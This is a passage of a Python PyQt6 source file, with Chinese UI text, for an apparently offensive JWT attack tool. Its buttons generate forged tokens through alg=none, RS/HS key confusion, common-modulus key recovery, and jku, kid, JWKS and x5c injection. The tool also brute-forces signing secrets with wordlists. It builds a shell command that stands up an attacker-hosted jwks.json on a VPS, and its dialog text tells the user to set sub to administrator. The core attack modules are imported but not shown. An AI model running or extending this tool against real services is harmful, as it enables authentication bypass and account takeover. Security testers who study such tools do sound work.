        self.statusBar().showMessage(f"已回填 {len(tokens)} 个 token 到输入框")

    # ----------------------------------------------------------------
    #                          解码 / 编码 / 校验
    # ----------------------------------------------------------------
    def _action_decode(self) -> None:
        token = self._current_token()
        if not token:
            QMessageBox.warning(self, "提示", "请先粘贴 JWT Token")
            return
        try:
            info = jwt_codec.decode_token(token)
        except Exception as exc:
            QMessageBox.critical(self, "解码失败", str(exc))
            return
        self.header_edit.setPlainText(jwt_codec.pretty_json(info["header_raw"]))
        self.payload_edit.setPlainText(jwt_codec.pretty_json(info["payload_raw"]))
        self.verify_edit.setPlainText(info["signature_b64"])
        self.alg_combo.setCurrentText(str(info["header"].get("alg", "HS256")).upper())
        self.statusBar().showMessage("解码完成")

    def _action_encode(self) -> None:
        alg = self._current_alg()
        try:
            header = json.loads(self.header_edit.toPlainText() or "{}")
            payload = json.loads(self.payload_edit.toPlainText() or "{}")
        except Exception as exc:
            QMessageBox.critical(self, "JSON 错误", f"Header/Payload 不是合法 JSON: {exc}")
            return
        try:
            token = jwt_codec.encode_token(
                header, payload, self._secret_bytes_text(), alg,
                secret_mode=self.secret_mode.currentText(),
                private_key_pem=self._read_pem(),
            )
        except Exception as exc:
            QMessageBox.critical(self, "编码失败", str(exc))
            return
        # 编码结果统一输出到漏洞输出框
        self._write_tokens([vulns.VulnResult(
            title=f"编码生成 ({alg})",
            cve="N/A",
            description="由 Header + Payload + Secret 编码得到的 JWT",
            token=token,
            extra={},
        )])
        self.token_edit.setPlainText(token)
        self.statusBar().showMessage(f"已生成 JWT ({alg})")

    def _action_verify(self) -> None:
        token = self._current_token()
        if not token:
            QMessageBox.warning(self, "提示", "请先粘贴 JWT Token")
            return
        alg = self._current_alg()
        public_pem = self._read_pem()
        ok, msg = jwt_codec.verify_token(
            token, self._secret_bytes_text(), alg,
            secret_mode=self.secret_mode.currentText(),
            public_key_pem=public_pem,
        )
        prefix = "[+]" if ok else "[-]"
        self.verify_edit.setPlainText(f"{prefix} {msg}")
        if ok:
            QMessageBox.information(self, "校验结果", f"签名校验通过: {msg}")
        else:
            QMessageBox.warning(self, "校验结果", f"签名校验失败: {msg}")
        self.statusBar().showMessage(f"校验: {msg}")

    def _read_pem(self) -> Optional[str]:
        """尝试把 Secret 框中的内容当作公钥解析 (PEM / JWK JSON / 文件路径)."""
        return self._parse_key_material(self.secret_edit.toPlainText())

    # ----------------------------------------------------------------
    #                          漏洞按钮
    # ----------------------------------------------------------------
    def _vuln_prepare(self) -> Optional[Tuple[str, Optional[dict], Optional[dict]]]:
        """所有漏洞按钮的公共前置: 取输入框 token + 右侧编辑器当前内容.

        返回 (token, header, payload); header/payload 为 None 表示编辑器为空,
        由漏洞生成器回退解析原 token. 条件不满足时弹窗提示并返回 None.
        """
        token = self._current_token()
        if not token:
            QMessageBox.warning(self, "提示", "请先粘贴 JWT Token")
            return None
        parts = self._edited_parts()
        if parts is None:
            return None
        header, payload = parts
        return token, header, payload

    def _vuln_alg_none(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        self._write_tokens(vulns.alg_none_variants(token, header, payload))

    def _vuln_no_verify(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        self._write_tokens([vulns.no_verify_attack(token, header, payload)])

    def _vuln_payload_only(self) -> None:
        """无密钥时, 只替换中间 Payload 段, Signature 保持原样.

        必须先在右侧 Payload 编辑器里改好内容 (为空则无事可做).
        """
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        if payload is None:
            QMessageBox.warning(self, "提示",
                                "请先在右侧 Payload 编辑器里填写要替换的 Payload (如先解码再修改)")
            return
        self._write_tokens([vulns.payload_only_tamper(token, payload, header)])

    def _vuln_rs_hs(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        pem = self._parse_key_material(self.secret_edit.toPlainText())
        if pem is None:
            QMessageBox.warning(self, "需要公钥",
                                "请先在右侧 Secret 框提供公钥:\n"
                                "• 直接粘贴 jwks.json 里的 JWK JSON\n"
                                "• 或粘贴 PEM 文本 / 填 PEM 文件路径")
            return
        self._write_tokens([vulns.rs_to_hs_confusion(token, pem, header, payload)])

    def _vuln_common_modulus(self) -> None:
        """共模攻击 (无暴露公钥的算法混淆): 用两个 token 恢复公钥并自动填入 Secret.

        异步执行 (后台线程) — 1024+ bit 在纯 Python 下算几分钟, 不阻塞主窗口.
        进度条显示当前正在试的 e, 可随时取消.
        """
        lines = [l.strip() for l in self.token_edit.toPlainText().splitlines() if l.strip()]
        if len(lines) < 2:
            QMessageBox.warning(self, "需要两个 token",
                                "请在输入框粘贴同一私钥签发的两个 RS256 token (每行一个).\n"
                                "一般情况在系统登录两次 / 刷新页面即可拿到两个.")
            return

        token1, token2 = lines[0], lines[1]

        from PyQt6.QtWidgets import QProgressDialog
        self._cm_worker = CommonModulusWorker(token1, token2)
        self._cm_dlg = QProgressDialog(
            "共模攻击: 启动中 ...", "取消", 0, 100, self)
        self._cm_dlg.setWindowTitle("共模攻击 (后台计算)")
        self._cm_dlg.setWindowModality(Qt.WindowModality.WindowModal)
        self._cm_dlg.setMinimumDuration(0)
        self._cm_dlg.setAutoClose(False)
        self._cm_dlg.setAutoReset(False)

        def _on_progress(cur: int, total: int, label: str) -> None:
            self._cm_dlg.setLabelText(label)
            self._cm_dlg.setMaximum(total if total > 0 else 100)
            self._cm_dlg.setValue(cur)
            self.statusBar().showMessage(label)

        def _on_cancel() -> None:
            if self._cm_worker and self._cm_worker.isRunning():
                self._cm_worker.stop()
                self.statusBar().showMessage("正在取消 ...")

        slow_hint_shown = [False]

        def _on_slow_path() -> None:
            if not slow_hint_shown[0]:
                slow_hint_shown[0] = True
                # 检查 gmpy2 状态
                try:
                    from vulns_optimized import HAS_GMPY2
                    has_gmpy2 = HAS_GMPY2
                except ImportError:
                    has_gmpy2 = False

                if has_gmpy2:
                    QMessageBox.information(
                        self, "慢速兜底模式",
                        "加速版本未出结果, 已降级到纯 Python 兜底。\n\n"
                        "可能原因：\n"
                        "• 两个 token 不是同一私钥签发\n"
                        "• 签名算法不是 RS256\n"
                        "• 需要尝试其他 e 值\n\n"
                        "当前只尝试 e=3,5,17")
                else:
                    QApplication.clipboard().setText("pip install gmpy2")
                    QMessageBox.warning(
                        self, "⚠️ 未安装 gmpy2 - 慢速模式",
                        "当前配置下 e=65537 会很慢 (10-20分钟)。\n\n"
                        "✅ 推荐 - 安装 gmpy2:\n"
                        "  pip install gmpy2\n"
                        "  重启工具，支持 e=65537 (30-60秒)\n"
                        "  命令已复制到剪贴板\n\n"
                        "当前模式: 只尝试 e=3,5,17 (生产环境多为 e=65537)")

        def _on_done(candidates: list) -> None:
            self._cm_dlg.close()
            if self._cm_dlg.wasCanceled() or not candidates:
                if not candidates:
                    QMessageBox.warning(self, "未恢复出公钥",
                                        "尝试了 e=3,5,17 都没出结果 (快速模式)。\n\n"
                                        "可能原因:\n"
                                        "• 目标使用 e=65537 (生产环境最常见) - 需安装 gmpy2 才支持\n"
                                        "• 两个 token 不是同一私钥签发\n"
                                        "• 签名算法不是 RS256\n\n"
                                        "✅ 解决方案:\n"
                                        "1. pip install gmpy2 后重启工具 (支持 e=65537, 约30-60秒)\n"
                                        "2. 再次尝试即可")
                else:
                    self.statusBar().showMessage("已取消")
                return
            self._apply_cm_candidates(candidates)

        def _on_failed(msg: str) -> None:
            self._cm_dlg.close()
            QMessageBox.critical(self, "共模攻击失败", msg)

        self._cm_dlg.canceled.connect(_on_cancel)
        self._cm_worker.progress.connect(_on_progress)
        self._cm_worker.slow_path.connect(_on_slow_path)
        self._cm_worker.finished_ok.connect(_on_done)
        self._cm_worker.failed.connect(_on_failed)
        self._cm_worker.start()

    def _apply_cm_candidates(self, candidates: list) -> None:
        """共模攻击完成后: 填 Secret / Verify, 弹窗引导下一步."""
        best = candidates[0]
        self.secret_edit.setPlainText(best["pem"])
        all_pems = "\n\n".join(
            f"# 候选 {i+1}: e={c['e']}, {c['bits']} bit\n{c['pem']}"
            for i, c in enumerate(candidates))
        self.verify_edit.setPlainText(all_pems)
        QMessageBox.information(
            self, "公钥已恢复",
            f"恢复出 {len(candidates)} 个候选公钥, 第 1 个已填入右侧 Secret 框.\n"
            f"(e={best['e']}, {best['bits']} bit)\n\n"
            "下一步:\n"
            "1. 右侧 Payload 把 sub 改成 administrator;\n"
            "2. 点手动攻击组的 'RS->HS 混淆' 生成攻击 token;\n"
            "3. 若仍失败, 换下一个候选 (完整列表在右侧 Verify 框).")
        self.statusBar().showMessage(f"共模攻击: 恢复 {len(candidates)} 个候选公钥, 已填入 Secret")

    def _vuln_jwks(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        self._write_tokens(vulns.jwks_injection(token, header, payload))

    def _vuln_x5ct(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, _, payload = prep
        self._write_tokens(vulns.x5c_x5t_injection(token, payload))

    def _vuln_psychic(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, _, payload = prep
        self._write_tokens(vulns.psychic_signatures(token, payload))

    def _vuln_none_admin_combo(self) -> None:
        """alg=none + 右侧 Payload 编辑器当前内容 (原样使用) + 空签名 一键组合.

        用户在右侧 Payload 编辑器里修改 JSON (如 sub=admin) 后点此按钮;
        编辑器为空时回退使用原 token 的 payload.
        """
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, _, payload = prep
        self._write_tokens([vulns.alg_none_admin_combo(token, payload)])

    def _vuln_null_sig(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        self._write_tokens([vulns.null_signature(token, header, payload)])

    def _vuln_kid(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        self._write_tokens(vulns.kid_injection(token, base_header=header, payload=payload))

    def _vuln_jku(self) -> None:
        """jku 注入: 生成私钥重签的 Token + 一键 VPS 部署命令.

        弹窗输入完整 URL (http/https + 端口都自定); 一键部署命令
        自动复制到剪贴板, 用户 SSH 到 VPS 后整段粘贴即可.
        """
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        url, ok = QInputDialog.getText(self, "输入托管 JWKS 的 URL",
                                        "需要提供你自己的服务器用来起服务，只需要修改前面就好，默认/jwks.json后缀",
                                        text="http://xxx.xx.xx.xx:xx/jwks.json")
        if not ok:
            return
        url = (url or "").strip()
        if not url:
            QMessageBox.warning(self, "提示", "URL 不能为空")
            return
        # 从 URL 推断端口 (用作部署命令里 http.server 的端口提示)
        from urllib.parse import urlparse
        parsed = urlparse(url)
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        default_port_msg = f"{parsed.hostname}:{port}"

        result = vulns.jku_injection(token, url, header, payload)
        self._write_tokens([result])
        jwks = result.extra.get("jwks", "")
        if jwks:
            # 一键 VPS 部署命令: heredoc 用单引号 (<<'JWKS_EOF') 防止 shell 解析
            # JSON 里的特殊字符 ($ / ` / \ 等), JWKS 原样写入.
            deploy_cmd = (
                "mkdir -p ./jwt_tmp && cd ./jwt_tmp && "
                f"cat > jwks.json <<'JWKS_EOF'\n{jwks}\nJWKS_EOF\n"
                f"python3 -m http.server {port} --bind 0.0.0.0"
            )
            QApplication.clipboard().setText(deploy_cmd)
            QMessageBox.information(
                self, "一键部署命令已生成并复制",
                f"已生成攻击 Token (header.jku = {url})\nVPS 部署命令(已自动复制).\n{deploy_cmd}\n\n"
                "下一步:\n"
                f"1. 进入到你的 VPS服务器, 把剪贴板内容**整段粘贴**到终端, 回车 — "
                f"会自动写入 jwks.json 并起 HTTP 服务 (端口 {port});\n"
                f"2. 确认云控制台安全组放行 {port} 端口;\n"
                f"3. 开启后回到本工具，点击确定，然后点击左侧输出行复制攻击 Token就可以了;\n"
                f"注意. 别忘记在开始前修改右侧的payload嗷")

    def _vuln_claim(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        self._write_tokens(vulns.claim_abuse(token, header, payload))

    def _vuln_header_hints(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, _ = prep
        self._write_tokens(vulns.header_injection_hints(token, header))

    def _vuln_run_all(self) -> None:
        prep = self._vuln_prepare()
        if prep is None:
            return
        token, header, payload = prep
        pem = self._read_pem()
        self._write_tokens(vulns.run_all(token, pem, header, payload))

    # ----------------------------------------------------------------
    #                          字典
    # ----------------------------------------------------------------
    def _refresh_dict_combo(self) -> None:
        """重新扫描 password/ 目录, 把所有 .txt 文件加入下拉框 (保留当前文本)."""
        current = self.dict_combo.currentText()
        # 清掉旧条目但保留第 0 项的 "空" 选项
        while self.dict_combo.count() > 1:
            self.dict_combo.removeItem(1)
        if os.path.isdir(DEFAULT_DICT_DIR):
            for name in sorted(os.listdir(DEFAULT_DICT_DIR)):
                full = os.path.join(DEFAULT_DICT_DIR, name)
                if os.path.isfile(full):
                    self.dict_combo.addItem(full)
        # 也加入 wordlist.txt (项目自带)
        if os.path.exists(DEFAULT_DICT):
            # 仅在未出现时再加, 避免重复
            if DEFAULT_DICT not in [self.dict_combo.itemText(i)
                                     for i in range(self.dict_combo.count())]:
                self.dict_combo.addItem(DEFAULT_DICT)
        # 恢复选择
        idx = self.dict_combo.findText(current)
        if current:
            if idx >= 0:
                self.dict_combo.setCurrentIndex(idx)
            else:
                self.dict_combo.setCurrentText(current)   #  自定义路径

    def _pick_dict(self) -> None:
        path, _ = QFileDialog.getOpenFileName(self, "选择字典文件", "",
                                              "Text Files (*.txt);;All Files (*)")
        if path:
            # 加入下拉框 (若不存在), 并设为当前
            if self.dict_combo.findText(path) < 0:
                self.dict_combo.addItem(path)
            self.dict_combo.setCurrentText(path)

    def _load_pem(self) -> None:
        path, _ = QFileDialog.getOpenFileName(self, "选择 PEM 文件", "", "PEM (*.pem *.pub);;All Files (*)")
        if not path:
            return
        try:
            with open(path, "r", encoding="utf-8") as fp:
                text = fp.read()
        except Exception as exc:
            QMessageBox.critical(self, "加载失败", str(exc))
            return
        self.secret_edit.setPlainText(text)
        self.statusBar().showMessage(f"已加载 PEM: {path}")

    def _gen_char_dict(self) -> None:
        chars, ok = QInputDialog.getText(self, "字符集", "请输入字符集:", text="abcdefghijklmnopqrstuvwxyz0123456789")
        if not ok or not chars:
            return
        min_len, ok = QInputDialog.getInt(self, "最小长度", "字符最小长度", 1, 1, 8)
        if not ok:
            return
        max_len, ok = QInputDialog.getInt(self, "最大长度", "字符最大长度", 4, min_len, 8)
        if not ok:
            return
        path, _ = QFileDialog.getSaveFileName(self, "保存字符字典",
                                              os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                                           "genFuzzDict.txt"),
                                              "Text Files (*.txt)")
        if not path:
            return
        self.crack_status.appendPlainText(f"[*] 正在生成字符字典 {chars} 长度 {min_len}-{max_len} ...")
        total = cracker.gen_char_dict(chars, min_len, max_len, path)
        self.crack_status.appendPlainText(f"[+] 已写入 {total} 行到 {path}")
        # 加入下拉框并设为当前
        if self.dict_combo.findText(path) < 0:
            self.dict_combo.addItem(path)
        self.dict_combo.setCurrentText(path)

    # ----------------------------------------------------------------
    #                          爆破
    # ----------------------------------------------------------------
    def _start_crack(self) -> None:
        if self._worker and self._worker.isRunning():
            QMessageBox.information(self, "爆破中", "已有爆破任务在进行, 请先停止")
            return
        token = self._current_token()
        if not token:
            QMessageBox.warning(self, "提示", "请先粘贴 JWT Token")
            return
        try:
            # 先尝试解析, 以获取算法
            jwt_codec.decode_token(token)
        except Exception as exc:
            QMessageBox.critical(self, "Token 错误", str(exc))
            return

        dict_path = self.dict_combo.currentText().strip() or None
        cfg = cracker.CrackConfig(
            dict_path=dict_path,
            encrypt_mode=self.crack_mode.currentText(),
            alg=self._current_alg(),
            threads=max(2, (os.cpu_count() or 4) * 2),
        )
        self.crack_status.appendPlainText(
            f"[*] 启动爆破: alg={cfg.alg}, 模式={cfg.encrypt_mode}, 字典={cfg.dict_path or '(内置弱口令)'}"
        )
        self.progress_bar.setRange(0, 0)
        self.progress_bar.setValue(0)
        self._worker = CrackWorker(token, cfg)
        self._worker.progress.connect(self._on_crack_progress)
        self._worker.finished_ok.connect(self._on_crack_finished)
        self._worker.start()

    def _stop_crack(self) -> None:
        if self._worker and self._worker.isRunning():
            self._worker.stop()
            self.crack_status.appendPlainText("[*] 已发送停止信号, 等待线程结束 ...")
        else:
            self.crack_status.appendPlainText("[*] 当前无爆破任务")

    def _on_crack_progress(self, current: int, total: int, candidate: str) -> None:
        if total <= 0:
            self.progress_bar.setRange(0, 0)
        else:
            if self.progress_bar.maximum() != total:
                self.progress_bar.setRange(0, total)
            self.progress_bar.setValue(current)
        if candidate:
            self.statusBar().showMessage(f"爆破中... 尝试 {current}/{total or '?'}  最近: {candidate[:40]}")

    def _on_crack_finished(self, result: cracker.CrackResult) -> None:
        self.progress_bar.setRange(0, 100)
        self.progress_bar.setValue(100)
        if result.success:
            msg = (f"[+] 爆破成功!  secret={result.secret!r}  编码={result.matched_mode}  "
                   f"尝试={result.tried}  耗时={result.elapsed:.2f}s")
            self.crack_status.appendPlainText(msg)
            self.secret_edit.setPlainText(result.secret or "")
            QMessageBox.information(self, "爆破成功", msg)
        else:
            self.crack_status.appendPlainText(
                f"[-] 爆破结束, 未匹配. 尝试={result.tried} 耗时={result.elapsed:.2f}s"
            )
            QMessageBox.information(self, "爆破结束", "字典耗尽, 未找到匹配密钥")
        self.statusBar().showMessage("爆破结束")

    def _copy_crack_result(self) -> None:
        text = self.crack_status.toPlainText().strip()
        if not text:
            return
        QApplication.clipboard().setText(text)
        self.statusBar().showMessage("爆破日志已复制到剪贴板")


# ====================================================================
#                          入口
# ====================================================================

def main() -> int:
    app = QApplication(sys.argv)
    app.setStyle("Fusion")
    win = MainWindow()
    win.show()
    return app.exec()


if __name__ == "__main__":
    sys.exit(main())